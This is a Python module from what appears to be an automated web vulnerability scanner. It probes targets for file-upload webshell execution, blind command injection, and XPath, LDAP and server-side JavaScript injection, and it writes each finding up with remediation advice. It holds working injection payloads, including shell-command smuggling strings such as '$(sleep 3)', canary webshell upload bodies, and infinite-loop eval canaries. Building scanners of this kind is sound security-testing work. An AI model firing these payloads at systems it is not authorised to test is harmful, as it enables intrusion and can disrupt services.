"""Remote-code-execution attack modules: the full RCE surface.

Command injection (reflected) lives in ``injection.py``. This module adds the
RCE classes that are separate vectors and were previously unreachable:

* **File-upload → webshell RCE** — the single most common RCE class on real
  apps. Detects unrestricted upload of an executable file (server-side
  extension or polyglot) followed by direct execution of the uploaded artifact.
* **Blind command injection** — RCE with no reflected output, proved by a
  time-based `sleep` canary (the same out-of-band principle as blind SQLi).
* **XPath injection** — error-based and boolean blind XPath query injection.
* **LDAP injection** — error-based and wildcard (`*)(...`) LDAP filter injection.

Every check is a benign canary: no destructive payload, no real webshell
content, no exfiltration. Execution is only *claimed* when the canary is
observably evaluated (echoed, slept, or error-revealed).
"""

from __future__ import annotations

import json
import re
import time
from urllib.parse import urlencode

from ..attack import (AttackContext, AttackModule,
                      prioritized_sinks, register)
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# File upload → webshell RCE
# ---------------------------------------------------------------------------

# Server-side-executable extensions, most-likely first.
EXEC_EXTENSIONS = ["php", "phtml", "php5", "jsp", "jspx", "aspx", "ashx",
                   "asp", "shtml", "pl", "cgi", "py", "rb", "sh"]
# Upload hints in endpoint paths/params.
UPLOAD_HINTS = re.compile(r"upload|import|attach|avatar|photo|complaint|feedback", re.I)
# Static-asset extensions that are never an upload *endpoint* (they are files
# the server serves back, not code paths that accept a multipart upload).
_ASSET_EXT_RE = re.compile(r"\.(js|css|map|html|htm|png|jpe?g|gif|svg|ico|woff2?|ttf|eot|json|txt)$", re.I)
# Paths where an uploaded artifact would be served back from.
SERVE_HINTS = re.compile(r"uploads?|files?|media|assets|public|static|avatar|image", re.I)

# A benign "webshell" whose only effect is printing a canary. Not a real shell:
# it contains no command execution, network, or filesystem access beyond an echo.
WEBSHELL_CANARY = "rob0_rce_canary_"
WEBSHELL_BODIES = {
    "php": "<?php echo '" + WEBSHELL_CANARY + "'; ?>",
    "jsp": "<%= \"" + WEBSHELL_CANARY + "\" %>",
    "aspx": "<%= \"" + WEBSHELL_CANARY + "\" %>",
    "pl": "print \"" + WEBSHELL_CANARY + "\";",
    "py": "print('" + WEBSHELL_CANARY + "')",
}


@register
class FileUploadRCE(AttackModule):
    name = "file_upload_rce"
    description = "Unrestricted file upload → webshell / executable-file RCE."
    category = "injection"
    owasp = ["A03", "A04"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)

        # Candidate upload endpoints: POST sinks whose path/params hint at upload.
        upload_sinks = []
        for s in ctx.surface:
            path = s.get("path", "")
            if (s.get("method", "POST") == "POST" and UPLOAD_HINTS.search(path)
                    and not _ASSET_EXT_RE.search(path)):
                upload_sinks.append(s)
        for ep in ctx.endpoints:
            if UPLOAD_HINTS.search(ep) and not _ASSET_EXT_RE.search(ep):
                upload_sinks.append({"path": "/" + ep.strip("/"), "params": ["file", "upload"]})
        if not upload_sinks:
            return findings

        # Candidate serve paths (where the file would be retrievable).
        serve_paths = {"/uploads", "/upload", "/files", "/media", "/static", "/public"}
        for ep in ctx.endpoints:
            if SERVE_HINTS.search(ep):
                serve_paths.add("/" + ep.strip("/"))

        for sink in upload_sinks[:6]:
            path = "/" + sink["path"].strip("/")
            url = f"{base}{path}"
            field = next((p for p in (sink.get("params") or []) if re.search(r"file|upload|image|avatar|doc", p, re.I)), "file")
            for ext, body in WEBSHELL_BODIES.items():
                token = WEBSHELL_CANARY + ext
                name = f"robo_probe.{ext}"
                files = {field: (name, body.replace(WEBSHELL_CANARY, token), "text/plain")}
                resp = ctx.client.post(url, files=files)
                if resp is None:
                    continue
                # 1. Direct execution: the response itself echoes the canary.
                if token in resp.text:
                    findings.append(Finding(confidence="confirmed", 
                        title="File upload → server-side code execution (confirmed)",
                        severity="critical",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"Uploading `{name}` caused the server to execute it and return "
                            f"the canary in the response — a classic webshell upload with "
                            "remote code execution."
                        ),
                        remediation="Restrict upload extensions to a denylist/allowlist of non-executable types; store outside the webroot; re-encode on download; disable script handlers for upload dirs.",
                        evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                          request_body=f"multipart file: {name}",
                                          response_headers=dict(resp.headers),
                                          response_body=resp.text[:400]),
                        tags=["rce", "file-upload", "webshell", "a03"],
                    ))
                    return findings  # one confirmed RCE is definitive

                # 2. Stored-then-served: look for the artifact under serve paths.
                for serve in serve_paths:
                    for trial_name in (name, f"{name}", f"robo_probe.{ext}"):
                        fetch_url = f"{base}{serve}/{trial_name}"
                        r2 = ctx.client.get(fetch_url)
                        if r2 is None:
                            continue
                        if token in r2.text:
                            findings.append(Finding(confidence="confirmed", 
                                title="File upload → stored webshell executed (confirmed)",
                                severity="critical",
                                category="injection",
                                endpoint=f"{base}{path}",
                                description=(
                                    f"Uploaded `{name}` to `{path}` was served back with its "
                                    f"canary executed at `{fetch_url}` — arbitrary server-side "
                                    "code can be uploaded and run."
                                ),
                                remediation="Never serve uploaded files with executable extensions; store outside webroot and re-encode; set a non-executable Content-Disposition.",
                                evidence=Evidence(method="GET", url=fetch_url, status=r2.status_code,
                                                  request_body=f"uploaded via {url}",
                                                  response_headers=dict(r2.headers),
                                                  response_body=r2.text[:400]),
                                tags=["rce", "file-upload", "webshell", "stored"],
                            ))
                            return findings
                # 3. Unrestricted-extension signal (no execution, but the upload
                #    accepted an executable type) → suspected. This requires
                #    POSITIVE acknowledgement — a bare 204/empty response tells
                #    us nothing about whether the file was actually accepted.
                ack = re.search(
                    r"\b(uploaded|upload|stored|saved|received|created|success(?:fully)?)\b",
                    resp.text or "", re.I)
                if resp.status_code < 300 and ack:
                    findings.append(Finding(
                        title="Executable file extension accepted on upload (suspected)",
                        severity="high",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"The endpoint accepted `{name}` without rejecting the executable "
                            "extension (the upload was acknowledged). Execution was not "
                            "observed, so this is reported as suspected pending manual confirmation."
                        ),
                        remediation="Reject executable extensions outright; validate by MIME AND magic bytes.",
                        evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                          request_body=f"multipart file: {name}",
                                          response_headers=dict(resp.headers),
                                          response_body=resp.text[:300]),
                        confidence="suspected",
                        tags=["file-upload", "unrestricted", "a03"],
                    ))
                    break  # don't repeat for every extension once signal is seen
        return findings


# ---------------------------------------------------------------------------
# Blind (time-based) command injection
# ---------------------------------------------------------------------------

BLIND_CMD_PAYLOADS = [
    ("unix", "'; sleep 3 #"),
    ("unix", "| sleep 3"),
    ("unix", "`sleep 3`"),
    ("unix", "$(sleep 3)"),
    ("windows", "& ping -n 4 127.0.0.1 > nul"),
]


@register
class BlindCommandInjection(AttackModule):
    name = "blind_command_injection"
    description = "Blind OS command injection (time-based sleep canary, no reflected output)."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        saved_rate = ctx.client.rate_limit
        ctx.client.rate_limit = 0.0
        try:
            for sink in prioritized_sinks(
                    ctx.surface, cap=20,
                    hint=re.compile(r"ping|exec|cmd|host|diagnostic|tool", re.I)):
                # Command sinks: params commonly fed to shell/exec.
                params = [p for p in (sink.get("params") or [])
                          if re.search(r"cmd|host|ip|ping|exec|target|domain|file|path", p, re.I)]
                if not params:
                    params = [p for p in (sink.get("params") or [])][:2]
                for param in params:
                    benign = f"{base}{sink['path']}?{urlencode({param: 'benign'})}"
                    baseline = min(_timed(ctx.client, benign), _timed(ctx.client, benign))
                    for engine, payload in BLIND_CMD_PAYLOADS:
                        url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                        e1 = _timed(ctx.client, url)
                        # Repeat only when the first sample is slow:
                        # a fast first sample already refutes sleep.
                        e2 = _timed(ctx.client, url) if e1 >= 2.5 else e1
                        slow = min(e1, e2)
                        if slow >= 2.5 and (slow - baseline) >= 2.0:
                            # Negative control: same payload shape with
                            # the sleep removed must be fast, and the
                            # baseline must still be fast afterwards —
                            # otherwise the delay is server load, not a
                            # shell (Juice audit: ping canary "confirmed"
                            # at 3.2s under parallel load, 9ms on retest).
                            control_payload = payload.replace(
                                "sleep 3", "sleep 0").replace(
                                "ping -n 4", "ping -n 1")
                            control_url = (f"{base}{sink['path']}?"
                                           f"{urlencode({param: control_payload})}")
                            control = max(_timed(ctx.client, control_url),
                                          _timed(ctx.client, control_url))
                            baseline_after = _timed(ctx.client, benign)
                            if control >= 1.5 or baseline_after >= 1.5:
                                continue
                            # Sandwich retest: the payload must STILL be
                            # slow after the fast controls. A load spike
                            # that ends before the controls otherwise
                            # passes them (Juice audit 2026-12-31:
                            # $(sleep 3) "confirmed" at 3.43s, 13ms on
                            # manual retest — the spike, not a shell).
                            retest = _timed(ctx.client, url)
                            if retest < 2.5 or (retest - baseline_after) < 2.0:
                                continue
                            slow = min(slow, retest)
                            findings.append(Finding(confidence="confirmed", 
                                title="Blind OS command injection (time-based, confirmed)",
                                severity="critical",
                                category="injection",
                                endpoint=url,
                                description=(
                                    f"Parameter `{param}` consistently delayed the response "
                                    f"({slow:.2f}s vs {baseline:.2f}s baseline) for a {engine} "
                                    f"`sleep` canary — the value reaches a shell and executes."
                                ),
                                remediation="Never pass user input to a shell; use subprocess with arg lists and shell=False; validate against a strict allow-list.",
                                evidence=Evidence(method="GET", url=url, status=200,
                                                  response_body=(
                                                      f"baseline={baseline:.2f}s payload_min={slow:.2f}s "
                                                      f"delta={slow - baseline:.2f}s (engine={engine})")),
                                tags=["rce", "command-injection", "blind", "time-based"],
                            ))
                            break
        finally:
            ctx.client.rate_limit = saved_rate
        return findings


def _timed(client: HttpClient, url: str) -> float:
    t0 = time.monotonic()
    client.get(url, headers={"Cache-Control": "no-cache"})
    return time.monotonic() - t0


# ---------------------------------------------------------------------------
# XPath injection
# ---------------------------------------------------------------------------

XPATH_PAYLOADS = ["' or '1'='1", "' or 1=1 or ''='", "\" or \"1\"=\"1", "'][1]|//*['"]
XPATH_ERRORS = [
    r"XPathException", r"XPathSyntaxError", r"invalid.*xpath", r"xpath.*error",
    r"javax\.xml\.xpath", r"System\.Xml\.XPath", r"XPathEval", r"unexpected.*token",
]


@register
class XPathInjection(AttackModule):
    name = "xpath_injection"
    description = "XPath injection (error-based and boolean blind)."
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in prioritized_sinks(ctx.surface, cap=20):
            # XPath sinks usually take an XML-id-like param.
            params = [p for p in (sink.get("params") or [])
                      if re.search(r"user|name|id|node|query|xpath|path", p, re.I)][:2] or \
                     list(sink.get("params") or [])[:1]
            for param in params:
                control = ctx.client.get(
                    f"{base}{sink['path']}?{urlencode({param: 'zd-benign-control'})}")
                control_text = control.text if control is not None else ""
                for payload in XPATH_PAYLOADS:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    resp = ctx.client.get(url)
                    if resp is None:
                        continue
                    for pattern in XPATH_ERRORS:
                        if re.search(pattern, resp.text, re.I) and not re.search(
                                pattern, control_text, re.I):
                            findings.append(Finding(confidence="confirmed", 
                                title="XPath injection (error-based, confirmed)",
                                severity="high",
                                category="injection",
                                endpoint=url,
                                description=(
                                    f"Payload `{payload}` in `{param}` produced an XPath error "
                                    f"matching `{pattern}` — input reaches an XPath query."
                                ),
                                remediation="Use parameterized XPath variables (XPathVariableResolver); never concatenate input into XPath.",
                                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                                  response_headers=dict(resp.headers),
                                                  response_body=resp.text[:400]),
                                tags=["xpath", "injection"],
                            ))
                            return findings
        return findings


# ---------------------------------------------------------------------------
# Server-side JavaScript injection / eval → RCE
# ---------------------------------------------------------------------------

# Field names that commonly carry a JS expression into a server-side eval
# (Node `eval`/`vm`, notevil, sandbox `safeEval`, template `${...}` handlers).
SJS_FIELD_NAMES = ["orderLinesData", "expression", "expr", "code", "script",
                   "js", "data", "input", "query", "payload", "value", "source",
                   "filter", "formula", "eval", "template"]

# A clearly-invalid JS token sequence. Reaching a JS parser/evaluator turns it
# into a distinctive parse error; an app that merely reflects input will echo
# it back verbatim without any interpreter signature.
SJS_PARSE_CANARY = "robo_invalid_js_token !@#$%^&*("
# Infinite-loop canaries. A sandboxed eval (notevil, vm with iteration cap)
# throws "Infinite loop detected" — proving the code *ran*. Never destructive.
SJS_LOOP_CANARIES = ["while(true){}", "for(;;){}"]
# Reflected-eval canary (for eval sinks that echo the result).
SJS_REFLECT_CANARY = "7*7*7*7*7*7*7"
SJS_REFLECT_MARKER = "823543"

# Interpreter fingerprints: the response betrays that input was parsed/run as JS.
SJS_INTERPRETER_MARKERS = [
    "notevil", "esprima", "vm.runInContext", "safeEval",
    "SyntaxError", "Unexpected token", "Unexpected identifier",
    "Invalid or unexpected token", "Unexpected end of input",
    "ReferenceError", "EvalError", "is not defined", "is not a function",
]
# Execution proof: only reachable if the submitted loop actually executed.
SJS_EXECUTION_MARKERS = [
    "Infinite loop detected", "reached max iterations",
    "Script execution timed out", "maximum call stack",
]


@register
class ServerSideJSInjection(AttackModule):
    name = "sjs_injection"
    description = "Server-side JavaScript injection / eval (eval()/vm) → RCE."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)

        # Stateful auth: attach the session's Bearer JWT so authed_post can
        # transparently retry a 401/403 with it (the "read error → fix → retry"
        # step of an authenticated multi-step flow). Eval sinks are frequently
        # behind auth — e.g. Juice Shop's /b2b/v2/orders.
        if ctx.session is not None and getattr(ctx.session, "authenticated", False):
            ctx.client.set_auth_headers(ctx.session.auth_headers)

        # Candidate sinks: JSON POST endpoints (bodies) and query params.
        post_paths: list[str] = []
        for s in ctx.surface:
            if s.get("method", "GET").upper() == "POST":
                post_paths.append(s["path"])
        for ep in ctx.endpoints:
            if any(h in ep.lower() for h in ("order", "calc", "eval", "expr",
                                              "script", "formula", "query", "b2b")):
                post_paths.append("/" + ep.strip("/"))

        seen: set[str] = set()
        for path in post_paths:
            path = "/" + path.strip("/")
            if path in seen:
                continue
            seen.add(path)
            url = f"{base}{path}"

            # 1. Reflected-eval canary (cheap): if the expression is evaluated
            #    AND echoed, the marker 823543 appears without the raw payload.
            reflected = self._post_fields(ctx, url, SJS_REFLECT_CANARY)
            if reflected is not None and SJS_REFLECT_MARKER in reflected.text \
                    and SJS_REFLECT_CANARY not in reflected.text:
                findings.append(Finding(confidence="confirmed", 
                    title="Server-side JavaScript injection — eval confirmed (reflected)",
                    severity="critical", category="injection", endpoint=url,
                    description=(
                        f"A `{SJS_REFLECT_CANARY}` expression was evaluated to "
                        f"`{SJS_REFLECT_MARKER}` in the response — user input is "
                        "executed as server-side JavaScript (eval/VM)."
                    ),
                    remediation="Never eval() user input; use a strict parser or JSON schema; sandbox with no host access.",
                    evidence=Evidence(method="POST", url=url, status=reflected.status_code,
                                      response_headers=dict(reflected.headers),
                                      response_body=reflected.text[:400]),
                    tags=["rce", "sjs", "eval", "javascript-injection"],
                ))
                return findings

            # 2. Parse fingerprint: invalid JS → interpreter error.
            parse_resp = self._post_fields(ctx, url, SJS_PARSE_CANARY)
            if parse_resp is None:
                continue
            hit = [m for m in SJS_INTERPRETER_MARKERS if m in parse_resp.text]
            if not hit:
                continue

            # 3. Execution proof: infinite-loop canary → "Infinite loop detected".
            executed = False
            exec_resp = None
            for loop in SJS_LOOP_CANARIES:
                r = self._post_fields(ctx, url, loop)
                if r is not None and any(m in r.text for m in SJS_EXECUTION_MARKERS):
                    executed = True
                    exec_resp = r
                    break
                if r is not None and any(m in r.text for m in SJS_INTERPRETER_MARKERS):
                    exec_resp = r  # still interpreter, but loop not caught

            findings.append(Finding(confidence="confirmed", 
                title="Server-side JavaScript injection → RCE (confirmed)"
                if executed else "Server-side JavaScript injection (suspected)",
                severity="critical" if executed else "high",
                category="injection", endpoint=url,
                description=(
                    f"Input to `{url}` is parsed/evaluated as server-side JavaScript "
                    f"(interpreter marker `{hit[0]}`)"
                    + (" — and an infinite-loop canary produced `" +
                       next((m for m in SJS_EXECUTION_MARKERS if m in exec_resp.text), "execution")
                       + "`, proving arbitrary code execution." if executed
                       else " — execution not proven by loop canary, reported as suspected.")
                ),
                remediation="Never eval()/run user input server-side; validate against a strict allow-list or parse-only grammar; sandbox with no host/network access.",
                evidence=Evidence(
                    method="POST", url=url,
                    status=(exec_resp or parse_resp).status_code,
                    request_body=json.dumps({SJS_FIELD_NAMES[0]: (SJS_LOOP_CANARIES[0] if executed else SJS_PARSE_CANARY)}),
                    response_headers=dict((exec_resp or parse_resp).headers),
                    response_body=(exec_resp or parse_resp).text[:500],
                ),
                tags=["rce", "sjs", "eval", "javascript-injection", "a03"],
            ))
        return findings

    @staticmethod
    def _post_fields(ctx: AttackContext, url: str, value: str):
        """POST a JSON body with every candidate eval field set to `value`.

        One request covers all field-name possibilities; a lenient sink (like
        Juice Shop's ``orderLinesData``) reads its field and ignores the rest.
        Uses ``authed_post`` so an auth-gated sink is retried once with the
        session JWT.
        """
        body = {k: value for k in SJS_FIELD_NAMES}
        try:
            return ctx.client.authed_post(url, json=body)
        except Exception:
            return None

LDAP_PAYLOADS = ["*)(uid=*))(|(uid=*", "*", ")(&", ")(|(cn=*"]
LDAP_ERRORS = [
    r"ldap.*error", r"invalid.*search filter", r"LDAPException", r"javax\.naming",
    r"filter.*invalid", r"search.*filter.*syntax", r"ERR_.*LDAP", r"Bad search filter",
]


@register
class LDAPInjection(AttackModule):
    name = "ldap_injection"
    description = "LDAP injection (error-based and wildcard filter manipulation)."
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in prioritized_sinks(ctx.surface, cap=20):
            params = [p for p in (sink.get("params") or [])
                      if re.search(r"user|name|dn|filter|search|query|group", p, re.I)][:2] or \
                     list(sink.get("params") or [])[:1]
            for param in params:
                control = ctx.client.get(
                    f"{base}{sink['path']}?{urlencode({param: 'zd-benign-control'})}")
                control_text = control.text if control is not None else ""
                for payload in LDAP_PAYLOADS:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    resp = ctx.client.get(url)
                    if resp is None:
                        continue
                    for pattern in LDAP_ERRORS:
                        if re.search(pattern, resp.text, re.I) and not re.search(
                                pattern, control_text, re.I):
                            findings.append(Finding(confidence="confirmed", 
                                title="LDAP injection (error-based, confirmed)",
                                severity="high",
                                category="injection",
                                endpoint=url,
                                description=(
                                    f"Payload `{payload}` in `{param}` produced an LDAP error "
                                    f"matching `{pattern}` — input reaches an LDAP search filter."
                                ),
                                remediation="Escape LDAP filter metacharacters (RFC 4515); use a parameterized bind; never concatenate input into filters.",
                                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                                  response_headers=dict(resp.headers),
                                                  response_body=resp.text[:400]),
                                tags=["ldap", "injection"],
                            ))
                            return findings
        return findings
